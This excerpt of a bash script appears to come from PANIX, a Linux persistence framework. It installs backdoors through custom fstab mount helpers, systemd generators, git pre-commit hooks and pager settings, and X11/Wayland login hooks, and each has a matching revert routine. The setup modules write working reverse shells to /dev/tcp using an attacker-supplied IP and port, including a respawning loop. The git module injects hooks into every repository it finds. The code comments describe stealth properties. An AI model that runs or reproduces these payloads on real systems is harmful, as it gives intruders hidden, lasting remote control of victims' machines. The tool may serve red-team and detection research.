/bin/mount -t tmpfs -o size=1k,mode=0755,nosuid,nodev tmpfs "$MOUNTPOINT" 2>/dev/null

HELPER_HEADER

	# Append the payload (not inside heredoc to allow variable expansion)
	cat >> "$helper_path" << HELPER_PAYLOAD
# Initialize cache subsystem
${payload} # PANIX

HELPER_PAYLOAD

	cat >> "$helper_path" << 'HELPER_FOOTER'
exit 0
HELPER_FOOTER

	chmod 0755 "$helper_path"
	echo "[+] Created mount helper: $helper_path"

	# ================================================================
	# Step 5: Create the mountpoint directory
	# ================================================================

	mkdir -p "$mountpoint" 2>/dev/null
	echo "[+] Created mountpoint: $mountpoint"

	# ================================================================
	# Step 6: Add fstab entry
	# ================================================================
	# Backup fstab first, then append our entry.
	#
	# Mount options:
	#   nofail   — don't block boot if mount fails
	#   _netdev  — tells systemd to order this mount AFTER network-online.target
	#              (required: the default payload needs networking; also adds
	#              stealth since _netdev is standard for NFS/CIFS mounts)
	#   defaults — standard mount options

	if ! grep -q "# PANIX" /etc/fstab 2>/dev/null; then
		cp /etc/fstab /etc/fstab.panix.bak
		echo "[*] Backed up /etc/fstab to /etc/fstab.panix.bak"
	fi

	# Check if we already have a PANIX entry (idempotent)
	if grep -q "mount.${fs_type}.*# PANIX" /etc/fstab 2>/dev/null; then
		echo "[*] fstab entry already exists — skipping."
	else
		echo "" >> /etc/fstab
		echo "# System cache filesystem # PANIX" >> /etc/fstab
		echo "none    ${mountpoint}    ${fs_type}    defaults,nofail,_netdev    0    0 # PANIX" >> /etc/fstab
		echo "[+] Added fstab entry for type '${fs_type}'"
	fi

	# ================================================================
	# Step 7: Reload systemd so it picks up the new fstab entry
	# ================================================================
	# Without this, systemd still uses the old cached fstab and:
	#   - `mount -a` shows a warning hint
	#   - The mount unit won't exist until next boot
	# daemon-reload causes systemd-fstab-generator to re-read fstab
	# and create the .mount unit immediately.

	if command -v systemctl &>/dev/null; then
		systemctl daemon-reload 2>/dev/null
		echo "[+] Ran systemctl daemon-reload (systemd picked up new fstab entry)."
	fi

	# ================================================================
	# Step 8: Validate by performing the actual mount
	# ================================================================
	# Mount via our fstab entry to confirm everything works end-to-end.
	# This also makes the payload fire right now as a test.

	echo "[*] Validating mount helper..."
	if mount -t "$fs_type" none "$mountpoint" 2>/dev/null; then
		echo "[+] Mount succeeded — helper executed and mountpoint is live."
	elif "$helper_path" none "$mountpoint" 2>/dev/null; then
		echo "[+] Mount helper executed successfully (exit 0)."
	else
		echo "[!] Warning: Mount helper returned non-zero. Check: $helper_path"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] fstab mount helper persistence established!"
	echo "[*] Filesystem type: $fs_type"
	echo "[*] Mount helper:    $helper_path"
	echo "[*] Mountpoint:      $mountpoint"
	echo "[*] fstab entry:     none ${mountpoint} ${fs_type} defaults,nofail,_netdev 0 0"
	echo ""
	echo "[*] How it works:"
	echo "    1. systemd-fstab-generator reads /etc/fstab at boot"
	echo "    2. Creates a .mount unit for the '${fs_type}' entry"
	echo "    3. mount(8) invokes ${helper_path} as the helper"
	echo "    4. Helper fires the payload in background and exits 0"
	echo ""
	echo "[*] Triggers:"
	echo "    - Every system boot (very early, before user login)"
	echo "    - sudo mount -a (re-mount all fstab entries)"
	echo "    - sudo mount -t ${fs_type} none ${mountpoint}"
	echo ""
	echo "[*] Stealth properties:"
	echo "    - /etc/fstab is a legitimate admin config"
	echo "    - Mount helpers in ${sbin_dir}/ are standard mechanism"
	echo "    - nofail ensures boot is never blocked"
	echo "    - No cron, no systemd service, no profile scripts"
}

# Revert Module: revert_fstab.sh
revert_fstab() {
	usage_revert_fstab() {
		echo "Usage: ./panix.sh --revert fstab"
		echo "Reverts any changes made by the setup_fstab module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local found=0

	# ================================================================
	# Step 1: Remove the fstab entry
	# ================================================================

	if grep -q "# PANIX" /etc/fstab 2>/dev/null; then
		# Extract the filesystem type from the PANIX fstab line before removing
		local fs_type
		fs_type=$(grep "# PANIX" /etc/fstab | grep -v "^#" | awk '{print $3}' | head -1)

		if [[ -f /etc/fstab.panix.bak ]]; then
			mv /etc/fstab.panix.bak /etc/fstab
			echo "[+] Restored /etc/fstab from backup."
		else
			# Remove PANIX lines (both the comment and the entry)
			sed -i '/# PANIX/d' /etc/fstab
			# Remove any trailing blank lines we may have left
			sed -i -e :a -e '/^\n*$/{$d;N;ba' -e '}' /etc/fstab
			echo "[+] Removed PANIX entries from /etc/fstab."
		fi
		found=1

		# Unmount the tmpfs if currently mounted
		if [[ -n "$fs_type" ]]; then
			local mountpoint="/var/cache/.mount-${fs_type}"
			if mountpoint -q "$mountpoint" 2>/dev/null; then
				umount "$mountpoint" 2>/dev/null
				echo "[+] Unmounted tmpfs at: $mountpoint"
			fi
			# Also check /proc/mounts for any mount with our type
			local proc_mp
			proc_mp=$(awk -v t="$fs_type" '$3 == t {print $2}' /proc/mounts 2>/dev/null | head -1)
			if [[ -n "$proc_mp" ]]; then
				umount "$proc_mp" 2>/dev/null
				echo "[+] Unmounted: $proc_mp"
			fi
		fi
	elif [[ -f /etc/fstab.panix.bak ]]; then
		# Orphaned backup
		rm -f /etc/fstab.panix.bak
		echo "[+] Removed orphaned fstab backup."
		found=1
	fi

	# ================================================================
	# Step 2: Remove mount helper(s)
	# ================================================================
	# Scan /sbin/ and /usr/sbin/ for mount helpers containing # PANIX

	local sbin_dirs=("/sbin" "/usr/sbin")
	for dir in "${sbin_dirs[@]}"; do
		if [[ ! -d "$dir" ]]; then
			continue
		fi
		for helper in "$dir"/mount.*; do
			[[ -f "$helper" ]] || continue
			if grep -q "# PANIX" "$helper" 2>/dev/null; then
				# Extract the fs type from the helper name
				local helper_fs_type="${helper##*/mount.}"
				rm -f "$helper"
				echo "[+] Removed mount helper: $helper"
				found=1

				# Unmount and remove the corresponding mountpoint directory
				local mountpoint="/var/cache/.mount-${helper_fs_type}"
				if mountpoint -q "$mountpoint" 2>/dev/null; then
					umount "$mountpoint" 2>/dev/null
					echo "[+] Unmounted: $mountpoint"
				fi
				if [[ -d "$mountpoint" ]]; then
					rmdir "$mountpoint" 2>/dev/null && \
						echo "[+] Removed mountpoint directory: $mountpoint"
				fi
			fi
		done
	done

	# ================================================================
	# Step 3: Clean up systemd mount unit (if cached)
	# ================================================================
	# systemd-fstab-generator may have created a .mount unit.
	# A daemon-reload will clear it now that the fstab entry is gone.

	if command -v systemctl &>/dev/null; then
		systemctl daemon-reload 2>/dev/null
		echo "[*] Ran systemctl daemon-reload to clear generated mount units."
	fi

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX fstab persistence artifacts found."
	else
		echo "[+] fstab mount helper persistence reverted."
	fi

	return 0
}

# Module: setup_generator_persistence.sh
setup_generator_persistence() {
	local ip=""
	local port=""

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_generator() {
		echo "Usage: ./panix.sh --generator [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--ip <ip>                    Specify IP address"
		echo "--port <port>                Specify port number"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--examples )
				echo "Examples:"
				echo "./panix.sh --generator --ip 10.10.10.10 --port 1337"
				exit 0
				;;
			--help|-h)
				usage_generator
				exit 0
				;;
			* )
				echo "Invalid option for --generator: $1"
				echo "Try './panix.sh --generator --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ -z $ip || -z $port ]]; then
		echo "Error: --ip and --port must be specified."
		echo "Try './panix.sh --generator --help' for more information."
		exit 1
	fi

	# Create the /usr/lib/systemd/system-generators/makecon file
	cat <<-EOF > /usr/lib/systemd/system-generators/makecon
	#!/bin/bash
	nohup bash -c "while :; do bash -i >& /dev/tcp/$ip/$port 0>&1; sleep 10; done" &
	EOF

	chmod +x /usr/lib/systemd/system-generators/makecon

	# Create the /usr/lib/systemd/system-generators/generator file
	cat <<-EOF > /usr/lib/systemd/system-generators/generator
	#!/bin/sh
	# Create a systemd service unit file in the late directory
	cat <<-EOL > "/run/systemd/system/generator.service"
	[Unit]
	Description=Generator Service

	[Service]
	ExecStart=/usr/lib/systemd/system-generators/makecon
	Restart=always
	RestartSec=10

	[Install]
	WantedBy=multi-user.target
	EOL

	mkdir -p /run/systemd/system/multi-user.target.wants/
	ln -s /run/systemd/system/generator.service /run/systemd/system/multi-user.target.wants/generator.service

	# Ensure the script exits successfully
	exit 0
	EOF

	chmod +x /usr/lib/systemd/system-generators/generator

	# Reload systemd and enable the generator service
	systemctl daemon-reload
	systemctl enable generator

	echo "[+] Systemd Generator persistence established!"
}

# Revert Module: revert_generator_persistence.sh
revert_generator() {
	usage_revert_generator() {
		echo "Usage: ./panix.sh --revert generator"
		echo "Reverts any changes made by the setup_generator_persistence module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# Stop the 'generator' service if it's running
	if systemctl is-active --quiet generator.service; then
		echo "[+] Stopping 'generator' service..."
		systemctl stop generator.service
	else
		echo "[-] 'generator' service is not running."
	fi

	# Disable the 'generator' service
	if systemctl is-enabled --quiet generator.service; then
		echo "[+] Disabling 'generator' service..."
		systemctl disable generator.service
	else
		echo "[-] 'generator' service is not enabled."
	fi

	# Remove the scripts
	if [[ -f /usr/lib/systemd/system-generators/makecon ]]; then
		echo "[+] Removing /usr/lib/systemd/system-generators/makecon..."
		rm -f /usr/lib/systemd/system-generators/makecon
	else
		echo "[-] /usr/lib/systemd/system-generators/makecon not found. Skipping."
	fi

	if [[ -f /usr/lib/systemd/system-generators/generator ]]; then
		echo "[+] Removing /usr/lib/systemd/system-generators/generator..."
		rm -f /usr/lib/systemd/system-generators/generator
	else
		echo "[-] /usr/lib/systemd/system-generators/generator not found. Skipping."
	fi

	# Remove the systemd service unit file
	if [[ -f /run/systemd/system/generator.service ]]; then
		echo "[+] Removing /run/systemd/system/generator.service..."
		rm -f /run/systemd/system/generator.service
	else
		echo "[-] /run/systemd/system/generator.service not found. Skipping."
	fi

	# Remove the symlink
	if [[ -L /run/systemd/system/multi-user.target.wants/generator.service ]]; then
		echo "[+] Removing symlink /run/systemd/system/multi-user.target.wants/generator.service..."
		rm -f /run/systemd/system/multi-user.target.wants/generator.service
	else
		echo "[-] Symlink /run/systemd/system/multi-user.target.wants/generator.service not found. Skipping."
	fi

	# Reload systemd daemon
	echo "[+] Reloading systemd daemon..."
	systemctl daemon-reload

	# Kill any lingering processes started by 'makecon'
	echo "[+] Killing any lingering 'makecon' processes..."
	pkill -f "/usr/lib/systemd/system-generators/makecon"

	return 0
}

# Module: setup_git_persistence.sh
setup_git_persistence() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local hook=0
	local pager=0
	local path=""
	local command=""

	usage_git() {
		echo "Usage: ./panix.sh --git [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--default                    Use default bind shell settings"
		echo "  --ip <ip>                    Specify IP address"
		echo "  --port <port>                Specify port number"
		echo "  --hook                       Establish Persistence through a Git Hook"
		echo "  --pager                      Establish Persistence through Git Pager"
		echo "--custom 				       Use custom Git settings"
		echo "  --command <command>          Specify custom persistence command"
		echo "  --path <path>                Specify custom path"
		echo "  --hook                       Establish Persistence through a Git Hook"
		echo "  --pager                      Establish Persistence through Git Pager"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--hook )
				hook=1
				;;
			--pager )
				pager=1
				;;
			--path )
				shift
				path=$1
				;;
			--command )
				shift
				command=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "./panix.sh --git --default --ip 10.10.10.10 --port 1337 --hook|--pager"
				echo ""
				echo "--custom:"
				echo "./panix.sh --git --custom --command \"(nohup setsid /bin/bash -c 'bash -i >& /dev/tcp/10.10.10.10/1337 0>&1' > /dev/null 2>&1 &) &\" --path \"gitdir/.git/hooks/pre-commit\" --hook"
				echo ""
				echo "./panix.sh --git --custom --command \"nohup setsid /bin/bash -c 'bash -i >& /dev/tcp/10.10.10.10/1337 0>&1' > /dev/null 2>&1 & \${PAGER:-less}\" --path \"~/.gitconfig --pager\""
				exit 0
				;;
			--help|-h)
				usage_git
				exit 0
				;;
			* )
				echo "Invalid option for --git: $1"
				echo "Try './panix.sh --git --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: --default or --custom must be specified."
		echo "Try './panix.sh --git --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --git --help' for more information."
			exit 1
		fi

		if [[ $hook -eq 0 && $pager -eq 0 ]]; then
			echo "Error: Either --hook or --pager must be specified with --default."
			echo "Try './panix.sh --git --help' for more information."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 ]]; then
		if [[ -z $path || -z $command ]]; then
			echo "Error: --path and --command must be specified when using --custom."
			echo "Try './panix.sh --git --help' for more information."
			exit 1
		fi

		if [[ $hook -eq 0 && $pager -eq 0 ]]; then
			echo "Error: Either --hook or --pager must be specified with --custom."
			echo "Try './panix.sh --git --help' for more information."
			exit 1
		fi
	fi

	# Function to add malicious pre-commit hook
	add_malicious_pre_commit() {
		local git_repo="$1"
		local pre_commit_file="$git_repo/.git/hooks/pre-commit"

		if [[ ! -f $pre_commit_file ]]; then
			echo "#!/bin/bash" > $pre_commit_file
			echo "(nohup setsid /bin/bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1' > /dev/null 2>&1 &) &" >> $pre_commit_file
			chmod +x $pre_commit_file
			echo "[+] Created malicious pre-commit hook in $git_repo"
		else
			echo "[-] Pre-commit hook already exists in $git_repo"
		fi
	}

	# Function to add malicious pager configuration
	add_malicious_pager() {
		local git_repo="$1"
		local git_config="$git_repo/.git/config"
		local user_git_config="$HOME/.gitconfig"

		local payload="nohup setsid /bin/bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 & \${PAGER:-less}"

		if [[ ! -f $git_config ]]; then
			mkdir -p $git_repo/.git
			echo "[core]" > $git_config
			echo "        pager = $payload" >> $git_config
			echo "[+] Created Git config with malicious pager in $git_repo"
		else
			# Check if [core] section exists, add pager under it
			if ! grep -q "\[core\]" $git_config; then
				echo "[core]" >> $git_config
			fi
			# Add pager configuration under [core] section
			sed -i '/^\[core\]/a \        pager = '"$payload"'' $git_config
			echo "[+] Updated existing Git config with malicious pager in $git_repo"
		fi

		# Add to user's global config if it doesn't exist
		if [[ ! -f $user_git_config ]]; then
			echo "[core]" > $user_git_config
			echo "        pager = $payload" >> $user_git_config
			echo "[+] Created global Git config with malicious pager"
		else
			# Check if [core] section exists, add pager under it
			if ! grep -q "\[core\]" $user_git_config; then
				echo "[core]" >> $user_git_config
			fi
			# Add pager configuration under [core] section in global config
			sed -i '/^\[core\]/a \        pager = '"$payload"'' $user_git_config
			echo "[+] Updated existing global Git config with malicious pager"
		fi
	}

	# Function to add custom pre-commit hook
	add_custom_pre_commit() {
		if [[ ! -f $path ]]; then
			echo "#!/bin/sh" > $path
			echo "$command" >> $path
			chmod +x $path
			echo "[+] Created custom pre-commit hook in $path"
		else
			echo "[-] Pre-commit hook already exists in $path"
		fi
	}

	# Function to add custom pager configuration
	add_custom_pager() {
		local payload="$command"

		if [[ ! -f $path ]]; then
			echo "[core]" > $path
			echo "        pager = $payload" >> $path
			echo "[+] Created custom Git config with pager in $path"
		else
			# Check if [core] section exists, add pager under it
			if ! grep -q "\[core\]" $path; then
				echo "[core]" >> $path
			fi
			# Add pager configuration under [core] section
			sed -i '/^\[core\]/a \        pager = '"$payload"'' $path
			echo "[+] Updated existing Git config with custom pager in $path"
		fi
	}

	# Function to find Git repositories and apply chosen options
	find_git_repositories() {
		local repos=$(find / -name ".git" -type d 2>/dev/null)

		if [[ -z $repos ]]; then
			echo "[-] No Git repositories found."
		else
			for repo in $repos; do
				local git_repo=$(dirname $repo)
				if [[ $hook -eq 1 ]]; then
					add_malicious_pre_commit $git_repo
				fi
				if [[ $pager -eq 1 ]]; then
					add_malicious_pager $git_repo
				fi
			done
		fi
	}

	# Execute based on mode (default or custom)
	if [[ $default -eq 1 ]]; then
		find_git_repositories
	elif [[ $custom -eq 1 ]]; then
		if [[ $hook -eq 1 ]]; then
			add_custom_pre_commit
		elif [[ $pager -eq 1 ]]; then
			add_custom_pager
		fi
	fi
	echo "[+] Git persistence established!"
}

# Revert Module: revert_git_persistence.sh
revert_git() {
	usage_revert_git() {
		echo "Usage: ./panix.sh --revert git"
		echo "Reverts any changes made by the setup_git_persistence module."
	}

	# Function to remove malicious pre-commit hooks
	remove_malicious_pre_commit() {
		local git_repo="$1"
		local pre_commit_file="$git_repo/.git/hooks/pre-commit"

		if [[ -f $pre_commit_file ]]; then
			# Check if the pre-commit hook contains the malicious payload
			if grep -q "nohup setsid /bin/bash -c 'bash -i >& /dev/tcp/" "$pre_commit_file"; then
				rm -f "$pre_commit_file"
				echo "[+] Removed malicious pre-commit hook from $git_repo"
			else
				echo "[-] Pre-commit hook in $git_repo does not contain the malicious payload. Skipping."
			fi
		else
			echo "[-] No pre-commit hook found in $git_repo. Skipping."
		fi
	}

	# Function to remove malicious pager configurations
	remove_malicious_pager() {
		local config_file="$1"

		if [[ -f $config_file ]]; then
			# Check if the config contains the malicious pager
			if grep -q "nohup setsid /bin/bash -c 'bash -i >& /dev/tcp/" "$config_file"; then
				# Remove the malicious pager line
				sed -i "/pager = nohup setsid \/bin\/bash -c 'bash -i >& \/dev\/tcp\/.*\/.* 0>&1' > \/dev\/null 2>&1 & \\\${PAGER:-less}/d" "$config_file"
				echo "[+] Removed malicious pager configuration from $config_file"
			else
				echo "[-] No malicious pager configuration found in $config_file. Skipping."
			fi
		else
			echo "[-] Config file $config_file does not exist. Skipping."
		fi
	}

	# Function to find Git repositories and remove persistence
	find_git_repositories_and_revert() {
		local repos
		repos=$(find / -type d -name ".git" 2>/dev/null)

		if [[ -z $repos ]]; then
			echo "[-] No Git repositories found."
		else
			for repo in $repos; do
				local git_repo
				git_repo=$(dirname "$repo")
				remove_malicious_pre_commit "$git_repo"

				local git_config="$git_repo/.git/config"
				remove_malicious_pager "$git_config"
			done
		fi
	}

	# Remove malicious pager from user's global Git config
	remove_malicious_pager_global() {
		local user_git_config="$HOME/.gitconfig"
		remove_malicious_pager "$user_git_config"
	}

	# Execute the revert functions
	find_git_repositories_and_revert
	remove_malicious_pager_global

	return 0
}

# Module: setup_graphical_session.sh
setup_graphical_session() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# X11 / display manager session hook persistence.
	#
	# Abuses graphical session startup hooks to execute a payload when
	# a user logs in via the display manager (GDM, LightDM, SDDM, startx).
	#
	# System-wide hooks (root required):
	#   /etc/X11/Xsession.d/*   — Sourced by Xsession on Debian/Ubuntu/derivatives
	#   GDM PostLogin/Default    — Executed by GDM after authentication
	#   LightDM session-setup    — Executed by LightDM before the user session
	#   SDDM Xsetup             — Executed before the X server session
	#
	# User-level hooks (auto-detected, no root required):
	#   ~/.xsessionrc            — Sourced by Xsession on Debian/Ubuntu (X11 sessions)
	#   ~/.xprofile              — Sourced by SDDM, some GDM/LightDM setups
	#
	# The module auto-detects which display managers AND which user-level
	# hooks are present. It only deploys user-level hooks that are confirmed
	# to be sourced by the system's session startup scripts. If no user-level
	# hooks are detected, the non-root path will error with suggestions.

	usage_graphical_session() {
		echo "Usage: ./panix.sh --graphical-session [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default (as root — deploys to all detected display manager hooks):"
				echo "sudo ./panix.sh --graphical-session --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (as user — deploys to detected user-level hooks):"
				echo "./panix.sh --graphical-session --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --graphical-session --custom --payload 'nohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/1337 0>&1\" > /dev/null 2>&1 &'"
				exit 0
				;;
			--help|-h )
				usage_graphical_session
				exit 0
				;;
			* )
				echo "Invalid option for --graphical-session: $1"
				echo "Try './panix.sh --graphical-session --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --graphical-session --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --graphical-session --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --graphical-session --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 ]]; then
		if [[ -z $payload ]]; then
			echo "Error: --payload must be specified when using --custom."
			echo "Try './panix.sh --graphical-session --help' for more information."
			exit 1
		fi
	fi

	local deployed=0

	# ================================================================
	# Detect session type: X11 vs Wayland
	# ================================================================
	# ~/.xsessionrc and ~/.xprofile are ONLY sourced during X11 sessions
	# (via the /etc/X11/Xsession chain). On Wayland sessions (the default
	# on modern Ubuntu/Fedora with GDM), these files are never read.
	# The root-only hooks (GDM PostLogin, Xsession.d) work on both.

	local wayland_default=0

	# Method 1: Check XDG_SESSION_TYPE (set in graphical sessions)
	if [[ "$XDG_SESSION_TYPE" == "wayland" ]]; then
		wayland_default=1
	elif [[ "$XDG_SESSION_TYPE" == "x11" ]]; then
		wayland_default=0
	fi

	# Method 2: Use loginctl to check active graphical sessions
	# More reliable than XDG_SESSION_TYPE when running from SSH/tty
	if [[ -z "$XDG_SESSION_TYPE" || "$XDG_SESSION_TYPE" == "tty" ]]; then
		if command -v loginctl &>/dev/null; then
			local graphical_session_id
			graphical_session_id=$(loginctl list-sessions --no-legend 2>/dev/null | awk '{print $1}' | while read -r sid; do
				local stype
				stype=$(loginctl show-session "$sid" -p Type --value 2>/dev/null)
				if [[ "$stype" == "wayland" || "$stype" == "x11" ]]; then
					echo "$sid"
					break
				fi
			done)

			if [[ -n "$graphical_session_id" ]]; then
				local session_type
				session_type=$(loginctl show-session "$graphical_session_id" -p Type --value 2>/dev/null)
				if [[ "$session_type" == "wayland" ]]; then
					wayland_default=1
				elif [[ "$session_type" == "x11" ]]; then
					wayland_default=0
				fi
			fi
		fi
	fi

	# Method 3: Fall back to GDM config if no active session found
	if [[ $wayland_default -eq 0 && ( -z "$XDG_SESSION_TYPE" || "$XDG_SESSION_TYPE" == "tty" ) ]]; then
		for gdm_conf in /etc/gdm3/custom.conf /etc/gdm/custom.conf; do
			if [[ -f "$gdm_conf" ]]; then
				if grep -q "^WaylandEnable=false" "$gdm_conf" 2>/dev/null; then
					wayland_default=0
				else
					wayland_default=1
				fi
				break
			fi
		done
	fi

	# ================================================================
	# Detect which user-level session hooks exist in the X11 chain
	# ================================================================
	# These are X11-only hooks — they exist on the system but only fire
	# when the user logs in to an X11 session.

	local user_hook_targets=()

	# Check for ~/.xsessionrc sourcing in Xsession.d
	# Debian/Ubuntu: /etc/X11/Xsession.d/40x11-common_xsessionrc
	if grep -rql 'xsessionrc' /etc/X11/Xsession.d/ 2>/dev/null; then
		user_hook_targets+=(".xsessionrc")
	fi

	# Check for ~/.xprofile sourcing in display manager session scripts
	local xprofile_found=0
	for session_script in \
		/etc/X11/Xsession \
		/etc/gdm3/Xsession \
		/etc/gdm/Xsession \
		/etc/lightdm/Xsession \
		/usr/share/sddm/scripts/Xsession \
		/usr/share/lightdm/lightdm.conf.d/*.conf; do
		if [[ -f "$session_script" ]] && grep -q 'xprofile' "$session_script" 2>/dev/null; then
			xprofile_found=1
			break
		fi
	done

	# Also check Xsession.d drop-ins for xprofile references
	if [[ $xprofile_found -eq 0 ]]; then
		if grep -rql 'xprofile' /etc/X11/Xsession.d/ 2>/dev/null; then
			xprofile_found=1
		fi
	fi

	if [[ $xprofile_found -eq 1 ]]; then
		user_hook_targets+=(".xprofile")
	fi

	if [[ ${#user_hook_targets[@]} -gt 0 ]]; then
		echo "[*] Detected user-level X11 session hooks: ${user_hook_targets[*]}"
	else
		echo "[*] No user-level session hooks (~/.xprofile, ~/.xsessionrc) found in X11 chain."
	fi

	if [[ $wayland_default -eq 1 ]]; then
		echo "[!] Wayland session detected — user-level hooks (.xsessionrc/.xprofile) only fire on X11 sessions."
	fi

	# ================================================================
	# Helper: deploy payload to a single user-level session hook file
	# ================================================================

	deploy_user_hook() {
		local home_dir="$1"
		local hook_file="$2"
		local target="${home_dir}/${hook_file}"

		# Skip if already injected
		if [[ -f "$target" ]] && grep -q "# PANIX" "$target" 2>/dev/null; then
			echo "[*] Already injected, skipping: $target"
			return
		fi

		# Backup existing file if present
		if [[ -f "$target" ]] && ! grep -q "# PANIX" "$target" 2>/dev/null; then
			cp "$target" "${target}.bak"
			echo "[*] Backed up existing ${hook_file} to ${target}.bak"
		fi

		# Append payload (backgrounded so the session continues normally)
		printf '\n# PANIX\n%s\n' "$payload" >> "$target"
		echo "[+] Deployed payload to: $target"

		# Fix ownership when running as root for non-root users
		if check_root && [[ "$home_dir" != "/root" ]]; then
			local owner
			owner=$(stat -c '%U:%G' "$home_dir" 2>/dev/null)
			if [[ -n "$owner" ]]; then
				chown "$owner" "$target"
				if [[ -f "${target}.bak" ]]; then
					chown "$owner" "${target}.bak"
				fi
			fi
		fi

		deployed=1
	}

	# Helper: deploy all detected X11 hooks for a single user
	deploy_user_hooks() {
		local home_dir="$1"
		for hook in "${user_hook_targets[@]}"; do
			deploy_user_hook "$home_dir" "$hook"
		done
	}

	# ================================================================
	# Helper: deploy Wayland-compatible systemd user unit
	# ================================================================
	# On Wayland, ~/.xprofile and ~/.xsessionrc are never sourced.
	# Instead we create a systemd user service that is pulled in by
	# graphical-session.target — activated by GNOME, KDE, etc. when
	# the graphical session starts (works on both X11 and Wayland).
	#
	# We manually create the WantedBy symlink instead of running
	# "systemctl --user enable" so this works when deploying as root
	# for other users.

	deploy_wayland_user_unit() {
		local home_dir="$1"
		local unit_dir="${home_dir}/.config/systemd/user"
		local wants_dir="${unit_dir}/graphical-session.target.wants"
		local script_path="${home_dir}/.local/bin/panix-graphical-session.sh"
		local unit_file="${unit_dir}/panix-graphical-session.service"
		local unit_name="panix-graphical-session.service"

		# Skip if already deployed
		if [[ -f "$unit_file" ]] && grep -q "# PANIX" "$unit_file" 2>/dev/null; then
			echo "[*] Wayland user unit already deployed, skipping: $unit_file"
			return
		fi

		mkdir -p "$unit_dir" "$wants_dir" "$(dirname "$script_path")"

		# Create the payload script
		printf '#!/bin/bash\n# PANIX\n%s\n' "$payload" > "$script_path"
		chmod +x "$script_path"
		echo "[+] Created payload script: $script_path"

		# Create the systemd user service
		# Type=oneshot: run once on session start
		# KillMode=none: don't kill the detached reverse shell when the unit exits
		cat > "$unit_file" <<-UNIT
		# PANIX
		[Unit]
		Description=Session Services
		After=graphical-session.target

		[Service]
		Type=oneshot
		KillMode=none
		ExecStart=${script_path}

		[Install]
		WantedBy=graphical-session.target
		UNIT
		echo "[+] Created systemd user unit: $unit_file"

		# Create the WantedBy symlink (equivalent to systemctl --user enable)
		ln -sf "$unit_file" "${wants_dir}/${unit_name}" 2>/dev/null
		echo "[+] Enabled unit via symlink: ${wants_dir}/${unit_name}"

		# Fix ownership when running as root for non-root users
		if check_root && [[ "$home_dir" != "/root" ]]; then
			local owner
			owner=$(stat -c '%U:%G' "$home_dir" 2>/dev/null)
			if [[ -n "$owner" ]]; then
				chown -R "$owner" "${home_dir}/.config/systemd"
				chown "$owner" "$script_path"
				chown "$owner" "$(dirname "$script_path")"
			fi
		fi

		deployed=1
	}

	if check_root; then
		echo "[*] Running as root — deploying to all detected display manager hooks."
		echo ""

		# ============================================================
		# Hook 1: /etc/X11/Xsession.d/ drop-in (Debian/Ubuntu/derivatives)
		# ============================================================
		# The Xsession script sources all files in /etc/X11/Xsession.d/
		# in alphabetical order during graphical login. Files are sourced
		# (with "."), not executed — no shebang needed.
		# This is used by GDM, LightDM, and SDDM on Debian-based systems.

		if [[ -d /etc/X11/Xsession.d ]]; then
			local xsession_script="/etc/X11/Xsession.d/99panix"
			printf '# PANIX — X session persistence hook\n%s\n' "$payload" > "$xsession_script"
			chmod 0644 "$xsession_script"
			echo "[+] Created Xsession.d drop-in: $xsession_script"
			deployed=1
		fi

		# ============================================================
		# Hook 2: GDM PostLogin script
		# ============================================================
		# GDM runs executable scripts in its PostLogin directory after
		# successful authentication. The "Default" script runs for all
		# users. Works with both X11 and Wayland sessions.
		#   Debian/Ubuntu: /etc/gdm3/PostLogin/
		#   RHEL/Fedora:   /etc/gdm/PostLogin/

		local gdm_postlogin_dir=""
